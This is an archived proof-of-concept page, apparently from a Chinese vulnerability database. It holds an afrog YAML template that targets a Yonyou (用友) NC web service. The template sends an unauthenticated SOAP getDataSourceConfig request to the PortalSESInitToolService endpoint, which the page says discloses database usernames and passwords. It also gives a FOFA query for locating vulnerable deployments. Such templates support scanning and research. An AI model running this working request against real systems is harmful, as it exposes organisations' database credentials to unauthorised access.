---
title: 'yonyou-nc-portalsesInittoolservice-disclosure: 用友 portalsesInittoolservice 泄露数据库账号密码'
cve: ''
severity: 高危
type: ''
vendor: 用友
product: yonyou nc portalsesInittoolservice
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-portalsesInittoolservice-disclosure.yaml
biupoc_url: https://poc.biu.life/ti/HTzyUsSwSZW6mHcs4zukGfOSf8AaWy6hvbghKxhHPbvyIPejBCg4VUp4oSOYsQtrD40BHZ0tPQECokzsv272EbeHXU0hpx9oQvjKogrn-c6xu7WHTbW5bLqAzUqSfbfK6sgcJXGcaD9ZtMWb0D4
references:
- https://www.cnblogs.com/pursue-security/p/17685180.html
- https://www.ddpoc.com/DVB-2023-4017.html
- https://www.cnblogs.com/pursue-security/p/17685157.html
- https://cn-sec.com/archives/1365356.html
- https://cn-sec.com/archives/2281100.html
- https://zone.huoxian.cn/d/194-nc
- https://qkl.seebug.org/vuldb/ssvid-93319
- https://github.com/DSO-Lab/pocscan
---

# yonyou-nc-portalsesInittoolservice-disclosure: 用友 portalsesInittoolservice 泄露数据库账号密码

> 数据来源：[BiuPoC](https://poc.biu.life/ti/HTzyUsSwSZW6mHcs4zukGfOSf8AaWy6hvbghKxhHPbvyIPejBCg4VUp4oSOYsQtrD40BHZ0tPQECokzsv272EbeHXU0hpx9oQvjKogrn-c6xu7WHTbW5bLqAzUqSfbfK6sgcJXGcaD9ZtMWb0D4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：yonyou nc portalsesInittoolservice
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

用友 portalsesInittoolservice 泄露数据库账号密码fofa: app="用友-UFIDA-NC"

## PoC

```yaml
id: yonyou-nc-portalsesInittoolservice-disclosure

info:
  name: 用友 portalsesInittoolservice 泄露数据库账号密码
  author: zan8in
  severity: high
  verified: true
  description: |
    用友 portalsesInittoolservice 泄露数据库账号密码
    fofa: app="用友-UFIDA-NC"
  tags: yonyou,disclosure
  created: 2025/05/06

rules:
  r0:
    request:
      method: POST
      path: /uapws/service/nc.itf.ses.inittool.PortalSESInitToolService
      body: |
        <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:por="http://inittool.ses.itf.nc/PortalSESInitToolService">
        <soapenv:Header/>
        <soapenv:Body>
            <por:getDataSourceConfig/>
        </soapenv:Body>
        </soapenv:Envelope>
    expression: |
      response.status == 200 && 
      response.body.bcontains(b'<ns1:getDataSourceConfigResponse') &&
      response.body.bcontains(b'ns1:getDataSourceConfigResponse>')
expression: r0()
```

独立文件：[`pocs/2025/2025_yonyou-nc-portalsesinittoolservice-disclosure-用友-portalsesinittoolservice-泄露数据库账号密码.yaml`](../../pocs/2025/2025_yonyou-nc-portalsesinittoolservice-disclosure-用友-portalsesinittoolservice-泄露数据库账号密码.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yonyou-nc-portalsesInittoolservice-disclosure.yaml
- https://www.cnblogs.com/pursue-security/p/17685180.html
- https://www.ddpoc.com/DVB-2023-4017.html
- https://www.cnblogs.com/pursue-security/p/17685157.html
- https://cn-sec.com/archives/1365356.html
- https://cn-sec.com/archives/2281100.html
- https://zone.huoxian.cn/d/194-nc
- https://qkl.seebug.org/vuldb/ssvid-93319
- https://github.com/DSO-Lab/pocscan
